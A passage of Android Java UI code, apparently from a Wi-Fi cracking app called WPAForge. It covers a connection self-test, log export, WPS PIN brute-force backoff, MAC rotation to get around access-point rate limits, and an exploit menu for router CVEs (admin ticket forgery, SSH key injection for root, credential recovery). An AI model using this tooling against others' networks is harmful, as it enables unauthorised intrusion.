                        .append(cmdOut == null || cmdOut.trim().isEmpty() ? L.s("（无输出，正常）", "(none, normal)") : cmdOut.trim())
                        .append('\n');
                long newId = -1;
                String listDump = null;
                try {
                    listDump = sh.exec("cmd wifi list-networks", 5000);
                    newId = io.github.wlmosv_png.wpaforge.audit.ListNetworksParser.findNetId(listDump, ssid);
                } catch (Throwable ignored) {}
                sb.append(L.s("  新建配置 netId: ", "  new netId: ")).append(newId).append('\n');
                // 把保存列表完整打出来，便于定位「为什么找不到目标 netId」
                if (newId < 0) {
                    sb.append(L.s("  ⚠ 没找到目标配置，下面是 list-networks 完整输出:\n",
                            "  ! target config not found; full list-networks below:\n"));
                    if (listDump == null || listDump.trim().isEmpty()) {
                        sb.append("    (空)\n");
                    } else {
                        for (String ln : listDump.split("\n")) {
                            sb.append("    ").append(ln).append('\n');
                        }
                    }
                    // 同时报一下我们输入的 SSID 的字节形态（长度 + 是否有空格）
                    sb.append("  输入 SSID = [").append(ssid).append("] 长度=")
                            .append(ssid.length())
                            .append(" 含空格=").append(ssid.contains(" "))
                            .append("\n");
                }

                // ── 步骤 6：观察 15 秒 ──
                sb.append(L.s("\n【6/6】观察 15 秒\n", "\n[6/6] Watching 15s\n"));
                boolean hit = false;
                for (int i = 0; i < 30; i++) {
                    try { Thread.sleep(500); } catch (InterruptedException ignored) {}
                    String st = null;
                    try { st = sh.exec("cmd wifi status", 5000); } catch (Throwable ignored) {}
                    if (st == null) continue;
                    io.github.wlmosv_png.wpaforge.audit.SupplicantParser.Info info =
                            io.github.wlmosv_png.wpaforge.audit.SupplicantParser.parse(st);
                    if (info.raw && (i % 4 == 0 || info.isTargetConnected(ssid))) {
                        sb.append("  t=").append((i * 500) / 1000.0).append("s  ")
                                .append(info.ssid == null ? "-" : info.ssid)
                                .append(" / ").append(info.state == null ? "-" : info.state)
                                .append(" / ").append(info.ip == null ? "-" : info.ip)
                                .append(" / netId=").append(info.netId).append('\n');
                    }
                    if (info.isTargetConnected(ssid)) { hit = true; break; }
                }
                sb.append('\n');
                if (hit) {
                    sb.append(L.s("结论: ✓ 握手完成并拿到 IP —— 这个密码是对的，判定没问题。\n",
                            "Result: handshake completed and IP obtained - passphrase is correct.\n"));
                } else {
                    sb.append(L.s("结论: ✗ 15 秒内目标从未「握手完成 + 拿到 IP」。\n",
                            "Result: target never reached handshake-complete within 15s.\n"));
                    sb.append(L.s("  这说明系统确实没连上（密码不符 / 信号太弱 / 安全类型不匹配）。\n",
                            "  The system genuinely failed to connect (wrong passphrase / weak signal / security mismatch).\n"));
                }
                } finally {
                    // ── 收尾还原（最终审计 P0-1）──
                    // 无论成功、失败、中断还是异常，都必须走到这里；与启动补做共用同一把锁，
                    // 所以不会和服务的收尾恢复并发操作同一份 journal / 同一个目标配置。
                    sb.append(L.s("\n【还原】正在恢复目标原始配置…\n",
                            "\n[restore] restoring original config...\n"));
                    try {
                        io.github.wlmosv_png.wpaforge.audit.RestorePlan.Outcome o =
                                io.github.wlmosv_png.wpaforge.audit.RestoreRunner.runExclusiveForTask(
                                        guardEntry, testTaskId,
                                        io.github.wlmosv_png.wpaforge.audit.ConfigRestorer::restore);
                        if (o == null) {
                            sb.append(L.s("  ⚠ 本次未执行还原: ", "  ! restore not run: "))
                                    .append(io.github.wlmosv_png.wpaforge.audit.RestoreRunner.lastSummary())
                                    .append('\n');
                        } else {
                            sb.append("  ").append(o.summary()).append('\n');
                            if (!o.restored) {
                                sb.append(L.s("  ⚠ 原配置未确认还原：请手动重连该网络（口令可能需要重输）\n",
                                        "  ! original config not confirmed: reconnect manually\n"));
                            }
                        }
                    } catch (Throwable t) {
                        sb.append(L.s("  ✗ 还原异常: ", "  x restore threw: "))
                                .append(t.getClass().getSimpleName()).append('\n');
                    }
                }
            } else if (sh != null) {
                sb.append(L.s("\n【跳过】未通过保护检查，本次不执行任何会改动网络配置的步骤。\n",
                        "\n[skipped] guard failed - no config-touching steps were run.\n"));
            }

            final String body = sb.toString();
            ui.post(() -> new NetDialog(MainActivity.this,
                    L.s("连接自测结果", "Connection test result"), body)
                    .setPositive(L.s("知道了", "Got it"), null).show());
        }, "wpaforge-conntest").start();
    }

    /** 把日志复制到 Download 目录（应用私有目录不好进）。 */
    private void exportLog() {
        new Thread(() -> {
            java.io.File f = null;
            try {
                android.content.Intent it = new android.content.Intent(this,
                        io.github.wlmosv_png.wpaforge.CrackService.class);
                it.setAction("io.github.wlmosv_png.wpaforge.EXPORT_LOG");
                startService(it);
            } catch (Throwable ignored) {}
            // 直接也自己复制一份（不依赖服务活着）
            try {
                java.io.File dir = getExternalFilesDir("logs");
                java.io.File[] all = dir == null ? null : dir.listFiles();
                if (all != null && all.length > 0) {
                    java.io.File newest = null;
                    for (java.io.File x : all) {
                        if (!x.getName().startsWith("WPAForge-log-")) continue;
                        if (newest == null || x.lastModified() > newest.lastModified()) newest = x;
                    }
                    if (newest != null) {
                        java.io.File out = new java.io.File(
                                android.os.Environment.getExternalStoragePublicDirectory(
                                        android.os.Environment.DIRECTORY_DOWNLOADS),
                                newest.getName());
                        java.io.FileInputStream in = new java.io.FileInputStream(newest);
                        java.io.FileOutputStream os = new java.io.FileOutputStream(out);
                        byte[] b = new byte[8192];
                        int n;
                        while ((n = in.read(b)) > 0) os.write(b, 0, n);
                        in.close();
                        os.close();
                        f = out;
                    }
                }
            } catch (Throwable ignored) {}
            final java.io.File res = f;
            final String privPath = getExternalFilesDir("logs") == null
                    ? "（私有目录不可用）" : getExternalFilesDir("logs").getAbsolutePath();
            ui.post(() -> {
                String msg;
                if (res != null) {
                    msg = L.s("已导出:\n" + res.getAbsolutePath()
                                    + "\n\n全部日志在:\n" + privPath,
                            "Exported to:\n" + res.getAbsolutePath()
                                    + "\n\nAll logs in:\n" + privPath);
                } else {
                    msg = L.s("导出失败（可能没有存储权限）。\n\n日志目录:\n" + privPath,
                            "Export failed (no storage permission?).\n\nLog dir:\n" + privPath);
                }
                new NetDialog(MainActivity.this, L.s("导出日志", "Export log"), msg)
                        .setPositive(L.s("知道了", "Got it"), null).show();
            });
        }, "wpaforge-exportlog").start();
    }

    /** 连接选项两个开关的文案刷新 */
    private void refreshConnOptions() {
        if (connPinBtn == null || connRotBtn == null) return;
        connPinBtn.setText(Prefs.pinBssid(this)
                ? L.s("锁定 AP：开（-b 指定 BSSID）", "Pin AP: on (-b BSSID)")
                : L.s("锁定 AP：关（由系统选择 AP）", "Pin AP: off (system picks)"));
        connRotBtn.setText(Prefs.macRotate(this)
                ? L.s("更换随机 MAC：开（每次尝试换一个）", "Random MAC: on (new one per attempt)")
                : L.s("更换随机 MAC：关（沿用系统策略）", "Random MAC: off (system default)"));
    }

    // ---------------- WPS PIN 退避（2026-11-15）----------------

    /** 开新任务：清空退避计数与到点时间。策略对象下次用时按设置重建。 */
    private void wpsBackoffReset() {
        wpsBackoff = null;
        wpsPauseUntilMs = 0L;
        wpsPauseRemainSec = 0;
    }

    /**
     * 取（必要时按设置创建）退避策略。
     *
     * <p>参数只在创建那一刻读一次 —— 与「锁定 AP / 随机 MAC」同一条约定：
     * 正在跑的任务不中途换参数，改了设置要再点一次「开始」才生效。
     */
    private io.github.wlmosv_png.wpaforge.wps.WpsPinBackoff wpsBackoffOrCreate() {
        io.github.wlmosv_png.wpaforge.wps.WpsPinBackoff b = wpsBackoff;
        if (b == null) {
            b = new io.github.wlmosv_png.wpaforge.wps.WpsPinBackoff(
                    Prefs.wpsPauseOnReject(this), Prefs.wpsPauseSec(this));
            wpsBackoff = b;
        }
        return b;
    }

    /**
     * 需要时等满剩余的退避时间；**每 200ms 检查一次停止信号**，
     * 所以退避期间按「停止」是立刻生效的，不会等满一分钟。
     *
     * @return false = 等待期间被停止，调用方必须立刻收工
     */
    private boolean wpsBackoffWait() {
        long until = wpsPauseUntilMs;
        if (until <= 0L) return true;
        wpsPauseUntilMs = 0L;
        while (true) {
            long remainMs = until - System.currentTimeMillis();
            if (remainMs <= 0) break;
            if (wpsCancel || !wpsTaskMgr().isRunning()) {
                wpsPauseRemainSec = 0;
                return false;
            }
            int sec = (int) Math.max(1L, (remainMs + 999L) / 1000L);
            if (sec != wpsPauseRemainSec) {
                wpsPauseRemainSec = sec;
                runOnUiThread(this::refreshWpsProgress);
            }
            try {
                Thread.sleep(200L);
            } catch (InterruptedException ie) {
                Thread.currentThread().interrupt();
                wpsPauseRemainSec = 0;
                return false;
            }
        }
        wpsPauseRemainSec = 0;
        runOnUiThread(this::refreshWpsProgress);
        return true;
    }

    /** 两个退避开关的文案刷新。 */
    private void refreshWpsPauseOptions() {
        if (wpsPauseBtn == null || wpsPauseSecBtn == null) return;
        wpsPauseBtn.setText(Prefs.wpsPauseOnReject(this)
                ? L.s("被拒 / 超时后暂停：开", "Pause after reject/timeout: on")
                : L.s("被拒 / 超时后暂停：关", "Pause after reject/timeout: off"));
        wpsPauseSecBtn.setText(L.s("暂停时长：" + Prefs.wpsPauseSec(this) + " 秒（点一下换档）",
                "Pause length: " + Prefs.wpsPauseSec(this) + " s (tap to cycle)"));
    }

    /** 暂停时长按预设档位轮换（当前值不在预设里就回到默认档）。 */
    private static int nextPauseSec(int cur) {
        int[] presets = io.github.wlmosv_png.wpaforge.wps.WpsPinBackoff.PRESET_SEC;
        for (int i = 0; i < presets.length; i++) {
            if (presets[i] == cur) return presets[(i + 1) % presets.length];
        }
        return io.github.wlmosv_png.wpaforge.wps.WpsPinBackoff.DEFAULT_PAUSE_SEC;
    }

    /**
     * 设置页 —— 2026-10-24 重排。
     *
     * <h3>为什么重排</h3>
     * 改版前是「一个说明块接一个胶囊按钮」交替往下堆：同类的东西不在同一块里，
     * 组与组之间也没有边界，往下滚像一串散装控件（用户原话："设置页面很乱"）。
     * 现在统一成：**琥珀小节标题 + 一张卡装下该组的全部行**，行与行之间一条极淡分隔线；
     * 卡内的操作行是**扁平整行**（左标题 + 右 ›），不再是浮在页面上的大胶囊按钮。
     *
     * <h3>逐字未动</h3>
     * 每个设置键、默认值、点击回调、确认条件、读写方式与改版前完全相同
     * （PIN 的两条分支、一键修复的白名单命令、连接自测与导出日志的入口都原样保留）。
     */
    private void buildExploitTab() {
        pageExploit.removeAllViews();

        LinearLayout top = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        TextView t = new TextView(this);
        t.setText(L.s("漏洞利用", "Exploitation"));
        t.setTextSize(AmberTheme.FS_DISPLAY);
        t.setTextColor(TEXT);
        t.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        t.setIncludeFontPadding(false);
        top.addView(t);
        TextView sub = new TextView(this);
        sub.setTextSize(AmberTheme.FS_BODY);
        sub.setTextColor(TEXT_DIM);
        sub.setLineSpacing(px(3), 1f);
        sub.setText(L.s(
                "已实测的公开漏洞利用模块，每条都有公开 PoC、已对拍验证。先连上同一 WiFi/局域网、满足前提，即可在对应利用台里直接使用。",
                "Verified public exploit modules, each backed by a public PoC and validated. Join the same WiFi/LAN and meet the preconditions, then run it in the console."));
        top.addView(sub, topGap(8));
        pageExploit.addView(top);
        io.github.wlmosv_png.wpaforge.ui.GlassKit.springIn(top, 0L);

        pageExploit.addView(sectionLabel(L.s("模块", "MODULES")));

        LinearLayout mAsu = moduleCard(
                L.s("认证绕过 · 高危", "Auth bypass · high"), AmberTheme.WARN, AmberTheme.WARN_BG,
                "CVE-2026-93489",
                L.s("ASUS 路由器提权 → root", "ASUS router privilege to root"),
                L.s("未认证伪造管理员访问票 → 启用 SSH 注入公钥，拿到 root 权限。", "Forge an admin ticket, then enable SSH + inject a key → root."),
                io.github.wlmosv_png.wpaforge.ui.ExploitActivity.class);
        pageExploit.addView(mAsu, sectionGap());
        io.github.wlmosv_png.wpaforge.ui.GlassKit.springIn(mAsu, 60L);

        LinearLayout mGli = moduleCard(
                L.s("认证绕过 · 高危", "Auth bypass · high"), AmberTheme.WARN, AmberTheme.WARN_BG,
                "CVE-2026-19979",
                L.s("GL.iNet WebDAV 越权", "GL.iNet WebDAV overreach"),
                L.s("WebDAV COPY/MOVE 对目标路径不鉴权，越权读写路由器文件。", "WebDAV skips the destination check, reading/writing router files."),
                io.github.wlmosv_png.wpaforge.ui.GlinetWebdavActivity.class);
        pageExploit.addView(mGli, sectionGap());
        io.github.wlmosv_png.wpaforge.ui.GlassKit.springIn(mGli, 130L);

        LinearLayout mTp = moduleCard(
                L.s("认证绕过 · 中危", "Auth bypass · med"), AmberTheme.WARN, AmberTheme.WARN_BG,
                "CVE-2026-109506",
                L.s("TP-Link 管理员凭据恢复", "TP-Link admin credential recovery"),
                L.s("捕获一次登录，反推可用的管理员密码，拿到路由器管理权限。", "Capture one login, recover working admin passwords → router admin."),
                io.github.wlmosv_png.wpaforge.ui.TpLinkSuActivity.class);
        pageExploit.addView(mTp, sectionGap());
        io.github.wlmosv_png.wpaforge.ui.GlassKit.springIn(mTp, 200L);

        pageExploit.addView(sectionLabel(L.s("说明", "NOTES")));
        LinearLayout note = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        TextView nt = new TextView(this);
        nt.setTextSize(AmberTheme.FS_SMALL);
        nt.setTextColor(TEXT_DIM);
        nt.setLineSpacing(px(3), 1f);
        nt.setText(L.s(
                "· 前提：与目标路由器同网段、目标为受影响版本；每个利用台内都写明了硬条件。\n" +
                "· 加解密核心均已与公开 PoC 逐字节对拍；功能链路已对 mock 靶机验证。\n" +
                "· Stage 2 / 覆盖类操作会改设备配置，跑完请在利用台里「清理」。\n" +
                "· 仅用于自有或已授权设备。",
                "· Preconditions: same subnet as the target, affected firmware — each console lists its hard requirements.\n" +
                "· Crypto cores byte-identical to the public PoC; chains validated against mock targets.\n" +
                "· Stage 2 / overwrite actions modify the device — run Cleanup after.\n" +
                "· Authorised devices only."));
        note.addView(nt);
        pageExploit.addView(note, sectionGap());
        io.github.wlmosv_png.wpaforge.ui.GlassKit.springIn(note, 270L);
    }

    /** 漏洞利用首页的统一模块卡：徽标 + 标题 + 一句话 + 打开利用台。 */
    private LinearLayout moduleCard(String sevText, int sevFg, int sevBg, String cve,
                                    String title, String one, Class<?> cls) {
        LinearLayout card = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        LinearLayout badges = new LinearLayout(this);
        badges.setOrientation(LinearLayout.HORIZONTAL);
        TextView sev = new TextView(this);
        sev.setText(sevText);
        sev.setTextSize(AmberTheme.FS_LABEL);
        sev.setTextColor(sevFg);
        sev.setLetterSpacing(0.04f);
        sev.setPadding(px(10), px(4), px(10), px(4));
        sev.setBackground(roundBgStatic(sevBg, AmberTheme.RADIUS_CHIP));
        badges.addView(sev);
        LinearLayout.LayoutParams bl = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.WRAP_CONTENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        bl.leftMargin = px(8);
        TextView cv = new TextView(this);
        cv.setText(cve);
        cv.setTextSize(AmberTheme.FS_LABEL);
        cv.setTextColor(ACCENT);
        cv.setLetterSpacing(0.04f);
        cv.setPadding(px(10), px(4), px(10), px(4));
        cv.setBackground(roundBgStatic(AmberTheme.ACCENT_BG, AmberTheme.RADIUS_CHIP));
        badges.addView(cv, bl);
        card.addView(badges);

        TextView nm = new TextView(this);
        nm.setText(title);
        nm.setTextSize(AmberTheme.FS_TITLE);
        nm.setTextColor(TEXT);
        nm.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        card.addView(nm, topGap(10));

        TextView one2 = new TextView(this);
        one2.setText(one);
        one2.setTextSize(AmberTheme.FS_BODY);
        one2.setTextColor(TEXT_DIM);
        one2.setLineSpacing(px(3), 1f);
        card.addView(one2, topGap(6));

        final Class<?> target = cls;
        Button open = AmberTheme.action(this, dp, L.s("打开利用台", "Open console"), AmberTheme.BTN_PRIMARY);
        open.setOnClickListener(v -> startActivity(new android.content.Intent(this, target)));
        card.addView(open, topGap(12));
        return card;
    }

    private void buildSettingsTab() {
        if (radar != null) radar.stopSpin();

        // ---------------- 执行通道 ----------------
        pageSettings.addView(sectionLabel(L.s("执行通道", "Execution channel")));
        LinearLayout modeCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);

        modeInfo = new TextView(this);
        modeInfo.setTextSize(AmberTheme.FS_BODY);
        modeInfo.setTextColor(TEXT);
        modeInfo.setLineSpacing(px(4), 1f);
        modeCard.addView(modeInfo);

        modeReadyLabel = new TextView(this);
        modeReadyLabel.setTextSize(AmberTheme.FS_BODY);
        modeReadyLabel.setTextColor(TEXT_DIM);
        modeReadyLabel.setLineSpacing(px(4), 1f);
        modeCard.addView(groupDivider(12));
        modeCard.addView(modeReadyLabel, topGap(10));

        // 点一下重测 / 长按看证据 —— 这两个交互以前完全不可发现，这里直接写出来。
        TextView modeHint = new TextView(this);
        modeHint.setText(L.s("点一下重新检测 · 长按看完整检测证据",
                "Tap to re-check · long-press for full evidence"));
        modeHint.setTextSize(AmberTheme.FS_LABEL);
        modeHint.setTextColor(AmberTheme.TEXT_FAINT);
        modeCard.addView(modeHint, topGap(8));
        pageSettings.addView(modeCard);
        refreshModeReady();
        fillModeInfo();

        // ---------------- 语言 ----------------
        pageSettings.addView(sectionLabel(L.s("语言", "Language")));
        LinearLayout langCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        languageBtn = rowAction("");
        languageBtn.setOnClickListener(v -> showLanguagePicker());
        langCard.addView(languageBtn);
        pageSettings.addView(langCard);
        refreshLanguageRow();

        // ---------------- 权限 ----------------
        pageSettings.addView(sectionLabel(L.s("权限", "Permissions")));
        LinearLayout permCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        permLabel = new TextView(this);
        permLabel.setTextSize(AmberTheme.FS_BODY);
        permLabel.setTextColor(TEXT_DIM);
        permLabel.setLineSpacing(px(5), 1f);
        permCard.addView(permLabel);
        refreshPermLabel();

        // 权限在启动时已自动申请过，这里不再放手动申请按钮 ——
        // 放一个「申请缺失的权限」会让人以为不点就不给。
        // 只有「已被永久拒绝」（系统不再弹窗）时才给一个去处。
        permFixBtn = rowAction(L.s("去系统设置里允许", "Allow in system settings"));
        permFixBtn.setOnClickListener(v -> openAppSettings());
        permFixBtn.setVisibility(View.GONE);
        permCard.addView(groupDivider(10));
        permCard.addView(permFixBtn);
        pageSettings.addView(permCard);

        // ---------------- 保活状态 ----------------
        pageSettings.addView(sectionLabel(L.s("保活状态", "Keep-alive status")));
        LinearLayout aliveCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        keepAliveLabel = new TextView(this);
        keepAliveLabel.setTextSize(AmberTheme.FS_BODY);
        keepAliveLabel.setTextColor(TEXT_DIM);
        keepAliveLabel.setLineSpacing(px(5), 1f);
        aliveCard.addView(keepAliveLabel);
        refreshKeepAlive();

        Button fixAlive = rowAction(L.s("一键修复：写入系统白名单", "Fix now: write system whitelists"));
        fixAlive.setOnClickListener(v -> {
            Toast.makeText(this, L.s("正在写入…", "writing…"), Toast.LENGTH_SHORT).show();
            new Thread(() -> {
                final StringBuilder err = new StringBuilder();
                try {
                    String pkg = getPackageName();
                    io.github.wlmosv_png.wpaforge.audit.RootProber.exec(this,
                            new String[]{"su", "-c", "dumpsys deviceidle whitelist +" + pkg}, 8000);
                    String cur = io.github.wlmosv_png.wpaforge.audit.RootProber.exec(this,
                            new String[]{"su", "-c",
                                    "settings get global lspdoze.deepsleep.whitelist"}, 6000);
                    if (cur != null && !cur.contains(pkg)) {
                        String merged = cur.trim().isEmpty() ? pkg : cur.trim() + "," + pkg;
                        io.github.wlmosv_png.wpaforge.audit.RootProber.exec(this,
                                new String[]{"su", "-c",
                                        "settings put global lspdoze.deepsleep.whitelist '" + merged + "'"},
                                6000);
                    }
                } catch (Throwable t) {
                    err.append(t);
                }
                ui.post(() -> {
                    refreshKeepAlive();
                    Toast.makeText(this, err.length() == 0
                                    ? L.s("已写入系统白名单", "whitelists updated")
                                    : L.s("写入失败（需要 root）", "failed (root required)"),
                            Toast.LENGTH_SHORT).show();
                });
            }, "wpaforge-fix-alive").start();
        });
        aliveCard.addView(groupDivider(12));
        aliveCard.addView(fixAlive);
        pageSettings.addView(aliveCard);

        // ---------------- 诊断 ----------------
        pageSettings.addView(sectionLabel(L.s("诊断", "Diagnostics")));
        LinearLayout diagCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        TextView diagHint = new TextView(this);
        diagHint.setText(L.s(
                "连不上 / 判不出时，先用这里定位：\n"
                + "· 完整自检（长按上面那行「执行方式」）看环境\n"
                + "· 连接自测：真发一次连接命令，逐层报告判定过程\n"
                + "· 导出日志：把运行日志复制到 Download 目录，直接发出来",
                "When it fails, locate the cause here:\n"
                + "· Self-check (long-press the execution-mode line above)\n"
                + "· Connection test: really send one connect command and report layer by layer\n"
                + "· Export log: copy the run log to Download for sharing"));
        diagHint.setTextSize(AmberTheme.FS_BODY);
        diagHint.setTextColor(TEXT_DIM);
        diagHint.setLineSpacing(px(5), 1f);
        diagCard.addView(diagHint);

        Button connTest = rowAction(L.s("连接自测（发一次真实连接命令）",
                "Connection test (send one real connect)"));
        connTest.setOnClickListener(v -> showConnTestDialog());
        diagCard.addView(groupDivider(10));
        diagCard.addView(connTest);

        Button exportLog = rowAction(L.s("导出日志到 Download", "Export log to Download"));
        exportLog.setOnClickListener(v -> exportLog());
        diagCard.addView(groupDivider(4));
        diagCard.addView(exportLog);
        pageSettings.addView(diagCard);

        // ---------------- 应用锁 ----------------
        pageSettings.addView(sectionLabel(L.s("应用锁", "App lock")));
        LinearLayout lockCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        Button pinBtn = rowAction(L.s("PIN 锁", "PIN lock"));
        pinBtn.setOnClickListener(v -> {
            if (Prefs.pinEnabled(this)) {
                // 已设置 → 提供修改 / 清除
                /* U-03 统一（2026-12-05）：系统 setItems 列表 → NetDialog 图标项。
                 * 两项都是 PIN 操作，用同一个 HELP 图标保持轻量。 */
                final io.github.wlmosv_png.wpaforge.ui.NetDialog pd =
                        new io.github.wlmosv_png.wpaforge.ui.NetDialog(this,
                                L.s("PIN 锁已开启", "PIN lock is on"),
                                L.s("当前已启用 PIN 锁。", "A PIN lock is currently enabled."));
                pd.addIconItem(io.github.wlmosv_png.wpaforge.ui.DictIcons.Kind.HELP,
                        L.s("修改 PIN", "Change PIN"), null, false,
                        dd -> showPinSetup());
                pd.addIconItem(io.github.wlmosv_png.wpaforge.ui.DictIcons.Kind.HELP,
                        L.s("清除 PIN", "Remove PIN"), null, false,
                        dd -> confirmClearPin());
                pd.setNegative(L.s("取消", "Cancel"), null);
                pd.show();
            } else {
                showPinSetup();
            }
        });
        lockCard.addView(pinBtn);

        TextView pinHint = new TextView(this);
        pinHint.setText(L.s("设置后每次打开应用都要先输入 PIN 才能进入。",
                "Once set, the PIN must be entered each time the app is opened."));
        pinHint.setTextSize(AmberTheme.FS_BODY);
        pinHint.setTextColor(TEXT_DIM);
        pinHint.setLineSpacing(px(5), 1f);
        lockCard.addView(groupDivider(6));
        lockCard.addView(pinHint, topGap(8));
        pageSettings.addView(lockCard);

        // ---------------- 连接选项 ----------------
        pageSettings.addView(sectionLabel(L.s("连接选项", "Connection options")));
        LinearLayout connCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        connPinBtn = rowActionPlain("");
        connPinBtn.setOnClickListener(v -> {
            Prefs.setPinBssid(this, !Prefs.pinBssid(this));
            refreshConnOptions();
            Toast.makeText(this, connPinBtn.getText(), Toast.LENGTH_SHORT).show();
        });
        connCard.addView(arrowRow(connPinBtn));

        connRotBtn = rowActionPlain("");
        connRotBtn.setOnClickListener(v -> {
            Prefs.setMacRotate(this, !Prefs.macRotate(this));
            refreshConnOptions();
            Toast.makeText(this, connRotBtn.getText(), Toast.LENGTH_SHORT).show();
        });
        connCard.addView(groupDivider(2));
        connCard.addView(arrowRow(connRotBtn));

        TextView connHint = new TextView(this);
        connHint.setText(L.s(
                "· 锁定 AP：同名 SSID 有多个 AP 时，只跟你在破解页选中的那一个打交道（默认交给系统挑）\n"
                + "· 更换随机 MAC：每次尝试换一个新 MAC，缓解目标 AP 限流；目标若做了 MAC 白名单，开着会连不上\n"
                + "· 两项都在「下一个任务」开始时读取：正在跑的任务不会中途换参数，"
                + "再点一次「开始」才生效",
                "· Pin AP: when several APs share one SSID, talk only to the one you picked\n"
                + "· Random MAC: a new MAC per attempt eases AP rate limiting; breaks MAC-allowlisted targets\n"
                + "· Both are read when a task starts: a running task keeps the parameters "
                + "it began with; the change applies on the next Start"));
        connHint.setTextSize(AmberTheme.FS_BODY);
        connHint.setTextColor(TEXT_DIM);
        connHint.setLineSpacing(px(5), 1f);
        connCard.addView(groupDivider(8));
        connCard.addView(connHint, topGap(8));
        pageSettings.addView(connCard);
        refreshConnOptions();

        // ---------------- WPS PIN ----------------
        pageSettings.addView(sectionLabel(L.s("WPS PIN", "WPS PIN")));
        LinearLayout wpsCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        wpsPauseBtn = rowActionPlain("");
        wpsPauseBtn.setOnClickListener(v -> {
            Prefs.setWpsPauseOnReject(this, !Prefs.wpsPauseOnReject(this));
            refreshWpsPauseOptions();
            Toast.makeText(this, wpsPauseBtn.getText(), Toast.LENGTH_SHORT).show();
        });
        wpsCard.addView(arrowRow(wpsPauseBtn));
        wpsCard.addView(groupDivider(2));
        wpsPauseSecBtn = rowActionPlain("");
        wpsPauseSecBtn.setOnClickListener(v -> {
            Prefs.setWpsPauseSec(this, nextPauseSec(Prefs.wpsPauseSec(this)));
            refreshWpsPauseOptions();
            Toast.makeText(this, wpsPauseSecBtn.getText(), Toast.LENGTH_SHORT).show();
        });
        wpsCard.addView(arrowRow(wpsPauseSecBtn));

        TextView wpsPauseHint = new TextView(this);
        wpsPauseHint.setText(L.s(
                "· 被拒 / 超时后暂停：多数家用 AP 在连续几次 WPS 失败后会锁 WPS "
                + "一分钟，那段时间继续发是白撞；默认开着，嫌慢可以关。\n"
                + "· 暂停时长：与目标 AP 的锁定窗口同量级即可；点一下换一档。\n"
                + "· 暂停期间按「停止」立刻中断，不会等满。",
                "· Pause after reject/timeout: most home APs lock WPS for a minute "
                + "after repeated failures; on by default.\n"
                + "· Pause length: match the AP lockout window; tap to cycle.\n"
                + "· Stop aborts the pause immediately."));
        wpsPauseHint.setTextSize(AmberTheme.FS_BODY);
        wpsPauseHint.setTextColor(TEXT_DIM);
        wpsPauseHint.setLineSpacing(px(5), 1f);
        wpsCard.addView(groupDivider(8));
        wpsCard.addView(wpsPauseHint, topGap(8));
        pageSettings.addView(wpsCard);
        refreshWpsPauseOptions();

        // ---------------- 破解设置 ----------------
        pageSettings.addView(sectionLabel(L.s("破解设置", "Crack settings")));
        LinearLayout crackCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);

        /* 派生预算入口已于 2026-12-05 移除（方案 B）。
         *
         * 审计实测：完整画像在 120 / 600 / 2000 三档下产出完全相同（都是 117 条），
         * 因为各桶 cap 之和 118 已小于最小档位。滑块对绝大多数用户是空操作，
         * 却按它算耗时预估 —— 让用户以为调大能多跑。
         *
         * 现在候选量由「用户填了几个字段」决定，内部只有安全阀
         * Prefs.DERIVE_CAP，不再暴露给用户。 */

        TextView crackHint = new TextView(this);
        crackHint.setText(L.s(
                "· 派生预算：按线索／SSID 现场生成候选的条数上限。\n"
                + "  实测命中大多落在前 50 条，默认 120 已留余量；调大只是把长尾铺长。\n"
                + "· 手机一次只能连一个网络、无法并行，这是 Android 的限制；\n"
                + "  连接受目标响应速度影响：快的 AP 约 1 秒，慢的 5 秒以上。\n"
                + "· 建议先用目标派生 + 智能排序，几百条往往比十万条有效。",
                "· Derivation budget: cap on candidates built on the fly from hints / SSID.\n"
                + "  Most real hits land in the first 50; 120 is already generous —\n"
                + "  raising it only lengthens the tail.\n"
                + "· A phone can associate with one network at a time — no parallelism.\n"
                + "  That is an Android limit; a fast AP takes ~1s, a slow one 5s or more.\n"
                + "· Prefer target derivation + smart ranking: a few hundred entries\n"
                + "  usually beat a hundred thousand."));
        crackHint.setTextSize(AmberTheme.FS_BODY);
        crackHint.setTextColor(TEXT_DIM);
        crackHint.setLineSpacing(px(5), 1f);
        crackCard.addView(groupDivider(8));
        crackCard.addView(crackHint, topGap(8));
        pageSettings.addView(crackCard);

        // ---------------- 工具 ----------------
        pageSettings.addView(sectionLabel(L.s("工具", "Tools")));
        LinearLayout toolsCard = AmberTheme.card(this, dp, AmberTheme.RADIUS_CARD);
        Button saved = rowAction(L.s("本机已存 WiFi 自查", "Inspect saved Wi-Fi"));
        saved.setOnClickListener(v -> showSavedWifi());
        toolsCard.addView(saved);

        Button hist = rowAction(L.s("破解记录", "Crack history"));
        hist.setOnClickListener(v -> showHistory());
        toolsCard.addView(groupDivider(2));
        toolsCard.addView(hist);

        Button exp = rowAction(L.s("导出记录", "Export records"));
        exp.setOnClickListener(v -> doExport());
        toolsCard.addView(groupDivider(2));
        toolsCard.addView(exp);

        /* 画像数据概况 + 主动删除（P0-1 要求 9/10）。
         *
         * 审计要求「用户能主动删除画像数据，删后检查正式/临时/备份无明文副本」。
         * 这里给一行入口，只显示**计数与字节**，不显示任何内容 ——
         * 一个"列出全部画像"的界面本身就是新的泄露面。
         *
         * 与下面的「清理明文备份」分开：那是 history.csv/queue.json 的备份，
         * 这是 files/profile/*.seeds 及其 *.plain.bak。两者是不同的数据。 */
        {
            io.github.wlmosv_png.wpaforge.audit.ProfileStore.Summary ps =
                    io.github.wlmosv_png.wpaforge.audit.ProfileStore.summary(this);
            if (ps.targets > 0 || ps.backups > 0) {
                StringBuilder lbl = new StringBuilder();
                lbl.append(L.f("画像数据：%d 个目标 · %.1f KB",
                        "Profile data: %d target(s), %.1f KB",
